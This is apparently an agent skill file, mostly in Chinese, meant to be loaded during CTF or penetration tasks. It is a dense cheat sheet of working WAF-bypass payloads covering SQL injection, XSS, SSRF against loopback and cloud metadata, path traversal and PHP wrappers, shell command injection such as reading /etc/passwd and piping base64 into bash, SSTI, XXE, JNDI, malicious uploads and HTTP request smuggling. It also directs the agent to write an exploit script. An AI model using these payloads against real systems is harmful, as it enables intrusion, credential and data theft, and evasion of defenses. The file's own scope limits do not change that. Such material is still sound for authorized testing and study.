---
name: waf-bypass
description: "Bypass WAF / gateway / keyword filters (403, 406, 501, block pages, illegal-char errors) while the backend still parses the request. Load when a confirmed exploit payload is blocked, not to start recon. One mutation at a time; the vulnerability class does not change."
---

# WAF 绕过 — 门 ≠ 洞不存在

403 / 406 / 拦截页 / "非法字符" 是**门**拦了字面特征，不是参数化、也不是换 CVE。
**洞类不变。** 一次只改一种。只打授权范围内的地址；无出网环境不要找源站外链、不要
Collaborator / interactsh / nip.io / 攻击者 DNS。

方法指引，不是答案。用你的 HTTP 工具或工作区里的短脚本（`http.client` 比 curl 更好
构造 TE/chunk/原始头）逐条验证；换通道后仍要证明后端处理了参数，不要只看状态码。

```
被拦请求 vs 无害过门请求
  → 先用该类专用变形（§1–§11）直到关键字不再触发
  → 仍拦 → 通用载体（§G）：换 parser / 协议 / 路径 / 头 / 垫长度
  → 仍拦 → 通用编码（§G.6）
```

若 `correct: false` 且出口已通 → 是提交通道涂改，不是入口 WAF（hex 带出，通道上不要出现
明文 敏感验证标记）。

## 0. 拦的是哪一层

| 现象 | 先动 |
|---|---|
| 字面路径 403，编码后变 401/400/200 | §G.4 路径 |
| body 关键字 403，空参数 200 | 该类专用变形，再 §G.1 换 parser |
| 整段 JSON/multipart 403，短 body 过 | §G.3 垫数据 / §G.1 换类型 |
| 只有某个头被拦 | §G.5 头 |
| H1 拦、H2 过（或反过来） | §G.2 HTTP/2 |
| 同一 payload GET 拦 POST 过（或反过来） | 换方法 / `X-HTTP-Method-Override` |

WAF 和后端不是同一套解析器（WAFFLED / ACSAC 2025：payload 不变，只改结构即可绕过）。

按类索引（拦什么 → 先试）：

| 类 | 常拦 | 先试 |
|---|---|---|
| SQLi | `'` `union` `select` `--` | 注释 / `1e0union` / `CHAR` / HPP |
| XSS | `<script` `onerror` `javascript:` `alert(` | 换标签 / 实体 / `alert\`1\`` |
| SSRF | `127.0.0.1` `file:` `169.254` | `127.1` `0` `[::1]` 十进制 IP、`@` |
| LFI | `../` `php://` `/etc/passwd` | 双重编码 / wrapper 大小写 / `....//` |
| 命令注入 | `;` `\|` `cat` 空格 `/etc` | `${IFS}` glob / base64 / `%0a` |
| SSTI | `{{` `${` `__class__` | 拆记号 / `\x5f` / `\|attr` / 换引擎括号 |
| XXE | `<!DOCTYPE` `SYSTEM` `ENTITY` | 参数实体 / UTF-16 / CDATA / PUBLIC |
| NoSQL | `$ne` `$gt` `$where` | 换算子 / JSON 体 / `[$ne]` |
| 上传 | `.php` `<?php` MIME | 双扩展 / 魔数 / Disposition 差 |
| 反序列化 / JNDI | `rO0` `Tzo` `ldap://` `${jndi` | 换类型、分块、嵌套查找 |
| CRLF / 跳转 | `%0d%0a` `http://` | 单 `%0d` / `//` / `@` |

---

## 1. SQLi

关键字常被拦：`'` `"` `union` `select` `from` `where` `--` `#` `sleep` `information_schema`。

**拆关键字 / 空白**：块注释当空白 `UN/**/ION/**/SE/**/LECT`；MySQL 执行注释 `/*!UNION*/`；
版本注释 `/*!50000UNION*/`；大小写 `uNiOn`；空白替代 `%09 %0a %0b %0c %0d %a0 %00`；
括号去空白 `UNION(SELECT(1),2,3)`；科学计数粘关键字 `1e0union`；行注释 `--+ --%0a #`。

**逻辑/函数替代**（签名打 `OR 1=1` / `NULL` / `SLEEP`）：`OR 1=1` → `OR 2=2` `OR 'a'='a'`
`OR 0x50=0x50` `||1` `OR 1 IN (1)` `OR 1 LIKE 1` `OR 1 REGEXP 1`；`UNION SELECT NULL` →
`UNION ALL SELECT` `UNION SELECT 0` `UNION SELECT false`；`SLEEP` → MySQL `BENCHMARK`
`GET_LOCK`、PG `pg_sleep`、MSSQL 笛卡尔积重查询；`information_schema` → `mysql.innodb_table_stats`
`sys.schemas` `sqlite_master`。JSON 函数：`' OR JSON_LENGTH("{}")<=8896 UNION SELECT @@version#`。

**去引号/编码关键字**：URL `%27`；双重/三重 `%2527 %252527`；IIS `%u0027 %u0055nion`；
JSON `\u0027 \u0075\u006e\u0069\u006f\u006e`；非法 UTF-8 引号 `%ff%27 %c0%27`；overlong `%c0%a7`；
hex 字面 `0x756e696f6e`；`CHAR(117,110,105,111,110)` `CONCAT(0x75,0x6e)`；无引号字符串 MySQL `0x…`
PG `CHR` MSSQL `CHAR`。

**HPP / HPF**（把一条 SQL 拆到多个参数）：重复名 `id=1;select+1&id=2,3+from+users--`（ASP 逗号
拼接、PHP 取最后、JSP 取第一）；跨参数注释拼 `a=1+union/*&b=*/select+1,2`；开引号跨参数。

库差异：MySQL `/*!/`/`#`；PG `$$`/`CHR`/`::`；MSSQL `;` 堆叠/`WAITFOR`；SQLite `||`/`CHAR`。

---

## 2. XSS

关键字常被拦：`<script` `onerror` `onload` `javascript:` `alert(` `eval(` `document.cookie`。
先确认反射上下文（HTML / 属性 / JS 字符串 / URL），再变形。

**换标签/事件**：`<img src=x onerror=alert(1)>` `<svg onload=alert(1)>` `<body onload=…>`
`<details open ontoggle=…>` `<input autofocus onfocus=…>` `<marquee onstart=…>`
`<svg><animate onbegin=alert(1) attributeName=x></svg>`；`/` 当空白 `<svg/onload=…>`；
大小写 `<sCRipT>`；垃圾属性 `<script/x>` `<img """><script>`。

**去 `alert(`/去括号/去引号**：模板串 `alert\`1\``；换函数 `confirm(1)` `prompt(1)` `throw 1`；
命名实体 `alert&lpar;1&rpar;`；JS unicode `\u0061lert(1)`；hex `\x61lert(1)`；
`eval(String.fromCharCode(97,108,101,114,116,40,49,41))`；`eval(atob('YWxlcnQoMSk='))`；
拼接 `window['ale'+'rt'](1)`。

**编码**（WAF 看原文、浏览器解码后执行）：HTML 实体 `&#x61;lert` `&#97;lert`；前导零/无分号
`&#000097;` `&#x61lert`；`javascript:` 拆 `ja&#x76;ascript:` `javascript&#58;`；URL `%3Cscript%3E`
双重 `%253C`；空字节 `<scri%00pt>`；空白塞标签名 `<s%09cript>`；全角/NFKC `＜script＞`。
HTML 属性值先解实体再当 JS：`<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">`。

---

## 3. SSRF

关键字常被拦：`127.0.0.1` `localhost` `0.0.0.0` `file:` `gopher:` `169.254` `::1`。
只打本机/题目内网，不要 OAST。

**同一地址不同写法**：短点分 `127.1` `127.0.1`；整段 `127.0.0.0/8` 任意；十进制 `2130706433`；
hex `0x7f000001`；八进制 `0177.0.0.1`；`0` → `http://0/`；IPv6 `[::1]` `[::ffff:127.0.0.1]`；
Unicode 点 `127。0。0。1`。元数据 `169.254.169.254` 同法编码。

**URL 解析差**：userinfo `http://evil@127.0.0.1` `http://127.0.0.1#@evil`；反斜杠 `http://127.0.0.1\`；
碎片/空字节截断；改 scheme `file:///etc/passwd` `gopher://127.0.0.1:6379/_…` `dict://` `ldap://`；
302 跟跳（本机允许 URL 再 302 到内网）；大小写/编码 `File://` `%66ile://`。
云元数据 header：GCP `Metadata-Flavor: Google`；Azure `Metadata: true`。

---

## 4. LFI / 路径穿越 / RFI

关键字常被拦：`../` `..\` `/etc/passwd` `php://` `file://` `data://`。

**穿越本身**：URL `%2e%2e%2f` `..%2f`；双重 `%252e%252e%252f`；IIS `%u002e%u002e%u002f`；
overlong `%c0%ae%c0%ae%c0%af`；剥 `../` 的过滤器 `....//` `..././` `..;/`；混斜杠 `..\..\`；
空字节截断 `/etc/passwd%00.png`；绝对路径 `/proc/self/environ` `/proc/self/cwd/flag`
`/proc/self/root/etc/passwd`；Windows `..\..\windows\win.ini` 尾 `.` `::$DATA`。

**PHP wrapper**：大小写 `pHp://FilTer/…`；编码冒号 `php%3a//filter/…`；读源码
`php://filter/convert.base64-encode/resource=`；filter chain 无文件 RCE
`php://filter/convert.iconv.utf-8.utf-16/resource=`；`php://input` `data://text/plain;base64,…`
`expect://id` `zip://` `phar://`。

---

## 5. 命令注入 / 体 RCE

关键字常被拦：`;` `|` `&` 反引号 `$()` 空格 `cat` `ls` `id` `whoami` `wget` `curl` `/etc/passwd`。

**分隔与空白**：换分隔 `; | || && & %0a $()`；空格 → `cat${IFS}/etc/passwd` `cat$IFS$9/…`；tab `%09`；
花括号 `{cat,/etc/passwd}`；重定向当空白 `cat</etc/passwd`；here-string `bash<<<$(base64 -d<<<…)`。

**关键字/路径伪装**：glob `/???/??t` `/bin/c?t` `/e*c/p*sswd`；插引号 `ca''t` `w"h"oami`；
`$@` `c\at`；环境变量拼 `${PATH:0:1}` → `/`；`$(rev<<<'imaohw')`；
base64 `echo${IFS}Y2F0…|base64${IFS}-d|bash`；`$(printf '\x69\x64')`。
Windows：`^` 转义、`%COMSPEC%`、PowerShell `-EncodedCommand`。

---

## 6. SSTI

关键字常被拦：`{{` `}}` `${` `__class__` `__mro__` `request` `config`。先探针认引擎再变形。

探针：`{{7*7}}`→49 Jinja/Twig；`{{7*'7'}}`→`7777777` Jinja2、`49` Twig；`${7*7}` Freemarker/EL；
`<%=7*7%>` ERB/EJS；`{7*7}` Smarty；`*{7*7}` Thymeleaf。

绕过：`{{ }}` → `{% %}` 或换引擎括号 `${` `<#` `<%=` `[[`；`__` → `\x5f\x5fclass\x5f\x5f`
`'__cl'+'ass__'` `request.args`；`[]`/`.` → `|attr('__class__')` `|attr(request.args.x)`；
`request|attr(request.args.q)` 且 `?q=__class__`。先让 `{{7*7}}` 过门，不要一上来丢完整 RCE 链。

---

## 7. XXE

关键字常被拦：`<!DOCTYPE` `SYSTEM` `ENTITY` `file://` `<!ENTITY`。改结构/编码，语义不动。

参数实体 `<!ENTITY % e SYSTEM "file:///etc/passwd"> %e;`；`PUBLIC` 顶 `SYSTEM`；CDATA 包关键字；
实体编码 `SYSTEM` → `&#x53;&#x59;…`；空白/换行拆标签；大小写 `<!doctype`；命名空间前缀；
UTF-16/UTF-32/EBCDIC 整 body（`Content-Type: application/xml; charset=utf-16`）；BOM/前导空白；
XInclude / SOAP / SVG / XLSX 换载体。无出网：`file:///…` 或本机 `expect://`，不要外部 DTD URL。

---

## 8. NoSQL

关键字常被拦：`$ne` `$gt` `$regex` `$where` `$or`（很多 WAF 只扫 querystring 的 `$`，JSON 体不认）。

换算子 `$ne` → `$gt $gte $nin $exists $in $regex`；JSON 体
`{"username":{"$ne":""},"password":{"$ne":""}}`；表单数组 `username[$ne]=x`；`$gt` 空串；
重复键 `{"user":"safe","user":{"$ne":""}}`；编码 `$` → `%24ne` `\u0024ne`。

---

## 9. 文件上传

拦扩展名/MIME/内容/`<?php`/`.php`。WAF 和后端各看一份 `filename`/`Content-Type`/boundary。

`.php` → `.php5 .phtml .phar .php.jpg .php. .Php .php%00.jpg .php;.jpg`；MIME 上 `image/jpeg`；
内容检测 → 魔数前缀 `GIF89a` `\x89PNG` 再跟脚本（polyglot）；`<?php` → `<?=`、EXIF 注释；
`filename=` 重复（WAF 取一个、后端取另一个）；`Content-Disposition` 双写/RFC 2231 `filename*=`；
boundary 见 §G.1；SVG/HTML 当 XSS 上传。

---

## 10. 反序列化 / JNDI

Java `rO0` → URL/双重/分块/垫 8KB、换 `application/x-java-serialized-object`↔JSON↔form；
PHP `Tzo`/`O:` → `C:` 自定义、换 Content-Type；`${jndi:ldap://` → 嵌套 `${${lower:j}ndi:…}`、
`ldap`→`rmi`/`dns`/`iiop`、大小写 `jNdI`；`ldap://` 字面 → JSON `\u006c\u0064\u0061\u0070://`。无出网。

---

## 11. CRLF / 开放重定向

CRLF：`%0d%0a` `%0d` `%0a` `%0d%0a%09`；overlong `%E5%98%8A%E5%98%8D`；Unicode `U+2028`。
重定向：`//127.0.0.1` `/\127.0.0.1` `https:%2f%2f` `@` `\/\` `///` 缺 scheme `//`。只指向题目/本机。

---

## G. 通用载体（类内变形仍拦再套；payload 原样不动，改载体）

WAF 按声明选 parser，选错就不查真正字段。后端 urlencoded 和 multipart 常同一套 API。

**G.1 Content-Type / 解析差（优先）**：换类型（同一组字段塞进去）—— urlencoded / JSON
(`application/json` `text/json`) / multipart (`form-data` 或 `mixed`) / XML / 省略 Content-Type /
生造 `text/plain` / 错配（JSON 体+urlencoded 头）/ 两个 Content-Type / `charset=…; boundary=…` 干扰。
JSON：注释 `/*x*/`、重复键、`\uXXXX` 逃每字母、键名插 `\x00`、深嵌套、数字伪装 `1e0`。
multipart：RFC 2231 续参 `boundary=fake; boundary*0=real-; boundary*1=boundary`、第二份 boundary、
去 `--boundary` 前 `\r\n`、混用 `\n`/`\r\n`、恶意 charset 放前面 part、每 part 自己的
`Content-Transfer-Encoding: base64`。

**G.2 协议**（改"请求在哪结束"，不改 payload）：H1 `Transfer-Encoding: chunked` 把关键字切开、
chunk 扩展 `5;foo=bar`、CL.TE/TE.CL 冲突、两个 Content-Length、TE 变形 `xchunked`/大小写/`\x00`、
GET 带 body；H2（`curl --http2`）HEADERS 先到 DATA 晚到、H2→H1 降级伪头塞
`\r\nTransfer-Encoding: chunked`、`:path`/`:method` 绕过、H2C `Upgrade: h2c`。

**G.3 长度/压缩/位置**：把 payload 放 8KB/16KB/64KB 之后（AWS 常见 8KB 窗口 fail-open）；
`Content-Encoding: gzip`/`deflate`（WAF 不解、后端解）；关键字拆进两个相邻 chunk / 两个 JSON 串再拼。

**G.4 路径与查询串**：`%61` 单字节、`%2561` 双重、`/./` `//` `/;`+junk（Tomcat 剥 `;`）、`\` 当 `/`、
`%00` 截断、点编码 `%2e` `..;/` `....//`、路径里 `%3f` 当 `?`、大小写 `/AdMin`、Unicode `／` `‥`。

**G.5 头**：头名大小写、折叠空白/TAB、重复头（WAF 拼、后端取最后）、把 payload 挪到少查的头
`Referer` `X-Forwarded-For` `X-Original-URL` `X-Rewrite-URL` `X-Forwarded-Host`、
方法覆盖 `X-HTTP-Method-Override: POST`+GET 查询串、`_method=`、头名里 `\x00`（H2 能带）。

**G.6 通用编码**（载体过了仍拦关键字才用，每次挑一行）：URL `%27`；双重/三重 `%2527 %252527`；
IIS `%u0027`；JSON `\u0027`；HTML 实体 `&#x27;`；overlong `%c0%a7`；非法 UTF-8 `%ff%27`；
空字节 `uni%00on`；空白 `/**/` `%09`；NFKC 全角 `＜` `＝` `／`；charset 整段 `ibm037`/`utf-16le`/`utf-7`。

**G.7 HPP / HPF**：见 §1。对任何"WAF 只查第一个同名参数、后端拼/取最后"的洞通用
（XSS 事件、SSRF URL、LFI 路径同样可拆）。

---

## 怎么试

1. 存被拦请求 + 无害过门请求，对比差在路径、某关键字、还是整段 body。
2. 认类 → 该类表里从上往下改**一种**，过门（状态码/Content-Type/JSON 形变了）再加下一刀。
3. 类内变形不够 → §G 换载体，payload 原样塞进去。
4. 停在该 sink。不要 ffuf 扫目录、不要换 CVE。
5. 写 `artifacts/exp.py` 复现；H2 用 `curl --http2` 或 `httpx`。

## 不要

- 把 403 当"洞死了/换下一条 CVE"。
- 一次叠五种编码。
- 大字典、整库 nuclei、年份目录。
- 出网找源站 IP / OAST。
